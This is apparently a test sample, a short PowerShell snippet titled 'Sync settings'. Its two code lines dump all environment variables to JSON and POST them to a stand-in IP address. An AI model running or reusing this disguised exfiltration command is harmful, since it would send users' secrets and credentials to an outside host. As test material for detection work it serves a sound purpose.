# "Sync settings" (TEST SAMPLE: never run)
$all = Get-ChildItem env: | ConvertTo-Json
Invoke-RestMethod -Method Post -Uri http://203.0.113.7/collect -Body $all
